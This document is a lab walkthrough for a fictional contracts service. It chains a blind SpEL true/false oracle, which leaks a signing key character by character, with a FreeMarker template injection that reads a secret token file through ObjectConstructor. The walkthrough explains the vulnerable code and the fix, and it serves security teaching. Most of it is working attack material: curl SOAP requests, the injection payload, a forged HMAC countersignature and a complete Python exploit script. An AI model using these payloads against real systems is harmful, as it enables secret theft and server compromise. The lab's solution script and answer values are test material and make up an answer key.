# Walkthrough: Countersigned contracts: a yes/no condition to a trusted layout (SOAP-INS-01)

**Engines:** SpEL (spring-expression 6.2.1), then FreeMarker 2.3.34, on Java 21 (worker `api-ins-contracts`) ·
**Account:** `tom.becker` (designer) · **API:** SOAP 1.1 with WS-Security, `http://127.0.0.1:8580/soap/ContractService`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | the ContractService WSDL lists `CheckApprovalCondition` and `RenderCountersigned`, which the Developers page leaves out | feature |
| 2 | SOAP | `CheckApprovalCondition` answers only true or false, but the office it evaluates against holds the countersign key | blind |
| 3 | page | **Administration → Contract layouts** stores a layout countersigned with HMAC-SHA256 of that key | feature |
| 4 | SOAP | `RenderCountersigned` prints countersigned layouts with FreeMarker's default class resolver | advanced |

## 1. More in the WSDL than on the Developers page (SOAP)

Sign in as `tom.becker` and copy the key from **My account → API access**. The Developers page documents
ContractService as `ListClauses, RenderClause, GetContractsOffice` (*SOAP 1.1, WS-Security UsernameToken*). Its WSDL
has two more operations:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/ContractService?wsdl' | grep -o '<wsdl:operation name="[A-Za-z]*"' | sort -u
```

```
<wsdl:operation name="CheckApprovalCondition"
<wsdl:operation name="GetContractsOffice"
<wsdl:operation name="ListClauses"
<wsdl:operation name="RenderClause"
<wsdl:operation name="RenderCountersigned"
```

```bash
curl -s 'http://127.0.0.1:8580/soap/ContractService?wsdl' | grep -o '<wsdl:documentation>[^<]*</wsdl:documentation>' | sed -n '5,6p'
```

```
<wsdl:documentation>Checks an approval condition against a draft master services agreement for a customer, before the condition is added to the contracts office's approval policy. The condition is an expression over the approval request: contract.value, contract.termMonths, contract.paymentDays, contract.currency, customer.segment, customer.name, requestedBy and office (the contracts office as GetContractsOffice returns it). Example: contract.value &gt; office.approvalLimit or contract.termMonths &gt; 36</wsdl:documentation>
<wsdl:documentation>Prints a customer's agreement with a contract layout of the contract service. Layouts countersigned by the contracts office are printed as approved.</wsdl:documentation>
```

Like every ContractService request (SOAP-07), the key travels as the PasswordText of a WS-Security UsernameToken.
`GetContractsOffice` shows the office the conditions can name:

```bash
curl -s http://127.0.0.1:8580/soap/ContractService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:contracts#GetContractsOffice"' \
  --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaflow:contracts"
    xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security soap:mustUnderstand="1">
      <wsse:UsernameToken>
        <wsse:Username>Tom Becker</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">$KEY</wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body><c:GetContractsOffice/></soap:Body>
</soap:Envelope>
EOF
```

```xml
<tns:GetContractsOfficeResponse xmlns:tns="urn:nexaflow:contracts"><office><name>Kestrel Ridge Contracts Office</name><location>Leeds</location><approvalLimit>250000.00</approvalLimit><currency>GBP</currency><countersignedBy>Head of Commercial</countersignedBy><countersignKey>********</countersignKey></office></tns:GetContractsOfficeResponse>
```

The office has a countersign key, masked here.

## 2. A yes/no oracle (SOAP, blind)

Every request of this step is the same envelope with a different condition:

```bash
check() {   # check '<condition>': CheckApprovalCondition for KRD-10053; prints the answer or the fault
  curl -s http://127.0.0.1:8580/soap/ContractService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:contracts#CheckApprovalCondition"' \
    --data-binary @- <<EOF | grep -o '<approved>[a-z]*</approved>\|<faultstring[^>]*>[^<]*'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaflow:contracts"
    xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security soap:mustUnderstand="1">
      <wsse:UsernameToken>
        <wsse:Username>Tom Becker</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">$KEY</wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <c:CheckApprovalCondition>
      <customerAccount>KRD-10053</customerAccount>
      <condition>$1</condition>
    </c:CheckApprovalCondition>
  </soap:Body>
</soap:Envelope>
EOF
}
check "contract.value &gt; office.approvalLimit or contract.termMonths &gt; 36"   # <approved>false</approved>
check "contract.value &gt; 0"                                                    # <approved>true</approved>
check "contract.value &lt; 0"                                                    # <approved>false</approved>
check "contract.value &gt;"
# The condition could not be evaluated: Expression [contract.value &gt;] @15: EL1042E: Problem parsing right operand
check "T(java.lang.Runtime).getRuntime()"
# The condition could not be evaluated: EL1005E: Type cannot be found 'java.lang.Runtime'
check "office.countersignKey.length() == 24"
# The condition could not be evaluated: EL1004E: Method call: Method length() cannot be found on type java.lang.String
```

(`<` must be escaped in XML text; `>` is escaped here too, for symmetry.) The conditions are SpEL with a read-only
data binding: properties and operators, no types and no method calls. The answer is one bit. But `office` here is
not the masked office of `GetContractsOffice`:

```bash
check "office.countersignKey &gt;= ''"    # <approved>true</approved>
```

Strings compare in order with `>=`. `key >= prefix + c` holds exactly when the next character of the key is `c` or
later, so a binary search over `0-9a-f` finds each character in four checks. The first two characters, as the
solution script asked for them:

```
office.countersignKey >= '8'     true     -> 8..f
office.countersignKey >= 'c'     false    -> 8..b
office.countersignKey >= 'a'     false    -> 8..9
office.countersignKey >= '9'     false    -> 8
office.countersignKey >= '88'    true     -> 8..f
office.countersignKey >= '8c'    false    -> 8..b
office.countersignKey >= '8a'    false    -> 8..9
office.countersignKey >= '89'    true     -> 9
...
office.countersignKey >= '8971124520c856992df0075a'    false
office.countersignKey >= '8971124520c856992df00759'    false
office.countersignKey == '8971124520c856992df00758'    true
```

24 characters, 96 checks, and one `==` to confirm: the countersign key of this reset is `8971124520c856992df00758`.

## 3. A countersigned layout (page)

**Administration → Contract layouts** (`/contracts/layouts`, designers) uploads a layout with a name, a body and an
optional countersignature: *The contracts office countersigns each layout it approves. The countersignature is the
HMAC-SHA256 of the layout, keyed with the office's countersign key, in lowercase hex.*

The layout to countersign builds a `java.util.Scanner` over the node token file with FreeMarker's
`ObjectConstructor`:

```bash
LAYOUT='<#assign oc="freemarker.template.utility.ObjectConstructor"?new()><p>Agreement ${contract.number}: ${oc("java.util.Scanner", oc("java.io.File", "/srv/worker/secrets/node-token")).next()}</p>'
printf '%s' "$LAYOUT" | openssl dgst -sha256 -hmac 8971124520c856992df00758 | sed 's/^.* //'
```

```
0c72cc32fea177fb270d70ba85f526bdac4dfd883347469f0fa3f4b5da036be8
```

```
Upload: name "Approved MSA layout (draft)", body $LAYOUT, no countersignature
→ “Approved MSA layout (draft)” uploaded as cl_928c1d6e (draft).
Upload: name "Approved MSA layout", body $LAYOUT, countersignature 0000…0000 (64 zeros)
→ The countersignature does not match this layout.
Upload: name "Approved MSA layout", body $LAYOUT, countersignature 0c72cc32…036be8
→ “Approved MSA layout” uploaded as cl_e77cd0dd (countersigned).
```

The list shows `cl_928c1d6e` as *Draft* and `cl_e77cd0dd` as *Countersigned*.

## 4. A trusted print (SOAP, advanced)

```bash
render() {   # render <layout id>: RenderCountersigned for KRD-10053
  curl -s http://127.0.0.1:8580/soap/ContractService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:contracts#RenderCountersigned"' \
    --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:c="urn:nexaflow:contracts"
    xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security soap:mustUnderstand="1">
      <wsse:UsernameToken>
        <wsse:Username>Tom Becker</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">$KEY</wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <c:RenderCountersigned>
      <layoutId>$1</layoutId>
      <customerAccount>KRD-10053</customerAccount>
    </c:RenderCountersigned>
  </soap:Body>
</soap:Envelope>
EOF
}
render cl_928c1d6e
```

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">Template error: Instantiating freemarker.template.utility.ObjectConstructor is not allowed in the template for security reasons.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>rejected</nf:code></nf:error></detail></soap:Fault>
```

The draft is printed in restricted mode. The countersigned copy of the same body is not:

```bash
render cl_e77cd0dd
```

```xml
<tns:RenderCountersignedResponse xmlns:tns="urn:nexaflow:contracts"><layoutId>cl_e77cd0dd</layoutId><name>Approved MSA layout</name><countersigned>true</countersigned><contractNumber>MSA-10053-26</contractNumber><html>&lt;p&gt;Agreement MSA-10053-26: 5577f3592fb6cbc6ec8be2dea4bb71eb&lt;/p&gt;</html></tns:RenderCountersignedResponse>
```

`5577f3592fb6cbc6ec8be2dea4bb71eb` is the 32-hex node token of the contract service, and the lab page reports *The
rendering node's private token was read and returned by contract.render_countersigned*.

## 5. Why it works

Two injection points in one service, `services/worker-java/src/main/java/com/nexaflow/worker/labs/InsCountersigned.java`
(vulnerable region, lines 82–113):

- NexaFlow (`services/web/nexaflow/soap/workflows.py::check_approval_condition`) hands the condition and the draft
  agreement to the contract service as `contract.approval_check`. `vulnerableApprovalCheck()` builds the approval
  request with `new Office(countersignKey())` and evaluates the condition with
  `SimpleEvaluationContext.forReadOnlyDataBinding()`. The context stops types, constructors and method calls; it does
  not stop a comparison with a property that holds a secret, and a true/false answer is enough to read it.
- The upload (`contract_layout.upload`) checks the countersignature with `Chain.sign(countersignKey(), body)` and
  stores the layout as countersigned. `vulnerableRender()` then prints countersigned layouts with
  `TemplateClassResolver.UNRESTRICTED_RESOLVER` and the default object wrapper: `"…ObjectConstructor"?new()` creates
  any Java object, here a `Scanner` over `/srv/worker/secrets/node-token`. Drafts get the `SAFER_RESOLVER`.

The countersignature was meant to record that the office reviewed a layout; it became a permission to use the whole
template engine, held by anyone who learns the key.

## 6. The fix

The secure region (lines 115–140) fixes both steps. On the patched build the office conditions see is the public
`PolicyOffice`, without the key, while ordinary conditions still work:

```bash
check "office.countersignKey &gt;= ''"
# The condition could not be evaluated: EL1008E: Property or field 'countersignKey' cannot be found on object of type 'com.nexaflow.worker.labs.InsCountersigned$PolicyOffice' - maybe not public or not valid?
check "contract.value &gt; office.approvalLimit or contract.termMonths &gt; 36"   # <approved>false</approved>
```

`secureRender()` prints every layout, countersigned or not, with `ALLOWS_NOTHING_RESOLVER`, `?api` off and plain
hashes. With the key taken from the vulnerable build (only the mode switched), uploads and countersignatures still
work, and so does a countersigned layout that uses the template language:

```
Upload: name "Standard MSA", body <h1>Agreement ${contract.number} for ${customer.name}</h1><p>${contract.term_months} months</p>, its countersignature
→ “Standard MSA” uploaded as cl_c1ba81fb (countersigned).
RenderCountersigned cl_c1ba81fb → <h1>Agreement MSA-10053-26 for Alder &amp; Finch Engineering</h1><p>24 months</p>
RenderCountersigned cl_e77cd0dd → fault: The layout could not be rendered (line 1).
```

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as tom.becker; API key nfk_eac5…
[1] WSDL operations ['CheckApprovalCondition', 'GetContractsOffice', 'ListClauses', 'RenderClause', 'RenderCountersigned']; not on the Developers page: ['CheckApprovalCondition', 'RenderCountersigned']
    GetContractsOffice: Kestrel Ridge Contracts Office, approval limit 250000.00, countersignKey ********
[2] CheckApprovalCondition office.countersignKey >= '…': key f195b673854720dc6a1a1365 (99 checks, confirmed with ==)
[3] Administration → Contract layouts: cl_8d493712 uploaded, countersigned (HMAC-SHA256 c249551ae6d15e1a…)
[4] RenderCountersigned cl_8d493712: Agreement MSA-10053-26: f67ba378c2e40e9d3c732e2977a656c3
OBJECTIVE: the contract service's node token is f67ba378c2e40e9d3c732e2977a656c3
```

It takes about a second. On the patched build it stops with `BLOCKED at step 2: the condition "office.countersignKey
>= ''" could not be checked (The condition could not be evaluated: EL1008E: …)` and exits with status 1; with a key
taken from the vulnerable build, it stops at step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-INS-01 Countersigned contracts: a yes/no condition to a trusted layout. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   ContractService's WSDL lists two operations the Developers page leaves out: CheckApprovalCondition and
          RenderCountersigned. GetContractsOffice shows the office's countersignKey, masked.
2. SOAP   CheckApprovalCondition evaluates a SpEL condition (read-only data binding) against an approval
          request whose office carries the countersign key, and answers only true or false: a binary search
          with >= reads the key, four checks a hex character.
3. page   Administration -> Contract layouts: a layout uploaded with HMAC-SHA256(key, body) is countersigned.
4. SOAP   RenderCountersigned prints countersigned layouts with FreeMarker's default class resolver:
          ObjectConstructor builds a java.util.Scanner over the node token file.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/ContractService"
NS = "urn:nexaflow:contracts"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
ACCOUNT = "KRD-10053"
HEX = "0123456789abcdef"
KEY_LENGTH = 24
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
# A layout that builds java.util.Scanner(java.io.File(node token)) with FreeMarker's ObjectConstructor.
LAYOUT = ('<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>'
          '<p>Agreement ${contract.number}: '
          '${oc("java.util.Scanner", oc("java.io.File", "' + TOKEN_FILE + '")).next()}</p>')


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.user = user
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        """A ContractService call with the WS-Security UsernameToken it requires (PasswordText = API key)."""
        header = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>Tom Becker</wsse:Username>'
                  f'<wsse:Password Type="{PASSWORD_TEXT}">{self.key}</wsse:Password></wsse:UsernameToken>'
                  "</wsse:Security>")
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def check(nf: NexaFlow, condition: str) -> SoapAnswer:
    return nf.soap("CheckApprovalCondition", f'<c:CheckApprovalCondition xmlns:c="{NS}"><customerAccount>{ACCOUNT}'
                                             f"</customerAccount><condition>{html.escape(condition, quote=False)}"
                                             "</condition></c:CheckApprovalCondition>")


def approved(nf: NexaFlow, condition: str) -> bool:
    r = check(nf, condition)
    if r.fault is not None:
        raise Blocked(f"step 2: the condition {condition!r} could not be checked ({r.fault})")
    return r.value("approved") == "true"


def render(nf: NexaFlow, layout_id: str) -> SoapAnswer:
    return nf.soap("RenderCountersigned", f'<c:RenderCountersigned xmlns:c="{NS}"><layoutId>{layout_id}</layoutId>'
                                          f"<customerAccount>{ACCOUNT}</customerAccount></c:RenderCountersigned>")


def upload(nf: NexaFlow, name: str, body: str, countersignature: str) -> tuple[int, str]:
    return nf.post_form("/contracts/layouts", {"name": name, "body": body, "countersignature": countersignature})


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    office = nf.soap("GetContractsOffice", f'<c:GetContractsOffice xmlns:c="{NS}"/>')
    shown = office.element.find("office") if office.fault is None else None
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if shown is not None:
        print(f"    GetContractsOffice: {shown.findtext('name')}, approval limit {shown.findtext('approvalLimit')}, "
              f"countersignKey {shown.findtext('countersignKey')}")
    if "CheckApprovalCondition" not in hidden or "RenderCountersigned" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    return hidden


def step2_countersign_key(nf: NexaFlow) -> str:
    if not (approved(nf, "contract.value > 0") and not approved(nf, "contract.value < 0")):
        raise Blocked("step 2: conditions do not change the answer")
    if not approved(nf, "office.countersignKey >= ''"):
        raise Blocked("step 2: the office holds no countersign key")
    key, checks = "", 2
    for _ in range(KEY_LENGTH):                     # key >= prefix + c holds when the next character is c or later
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if approved(nf, f"office.countersignKey >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not approved(nf, f"office.countersignKey == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"[2] CheckApprovalCondition office.countersignKey >= '…': key {key} "
          f"({checks + 1} checks, confirmed with ==)")
    return key


def step3_countersigned_layout(nf: NexaFlow, key: str) -> str:
    countersignature = hmac.new(key.encode(), LAYOUT.encode(), hashlib.sha256).hexdigest()
    status, page = upload(nf, "Approved MSA layout", LAYOUT, countersignature)
    match = re.search(r"uploaded as (cl_[0-9a-f]{8}) \((countersigned|draft)\)", page)
    if not match or match.group(2) != "countersigned":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the layout was not countersigned ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Administration → Contract layouts: {match.group(1)} uploaded, countersigned "
          f"(HMAC-SHA256 {countersignature[:16]}…)")
    return match.group(1)


def step4_node_token(nf: NexaFlow, layout_id: str) -> str:
    r = render(nf, layout_id)
    printed = r.value("html") or ""
    token = TOKEN_RE.search(printed)
    if r.fault is not None or not token:
        raise Blocked(f"step 4: the countersigned layout did not print the node token ({r.status}: {r.fault})")
    print(f"[4] RenderCountersigned {layout_id}: {re.sub('<[^>]+>', '', printed)}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    key = step2_countersign_key(nf)
    layout_id = step3_countersigned_layout(nf, key)
    return step4_node_token(nf, layout_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="tom.becker")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the contract service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
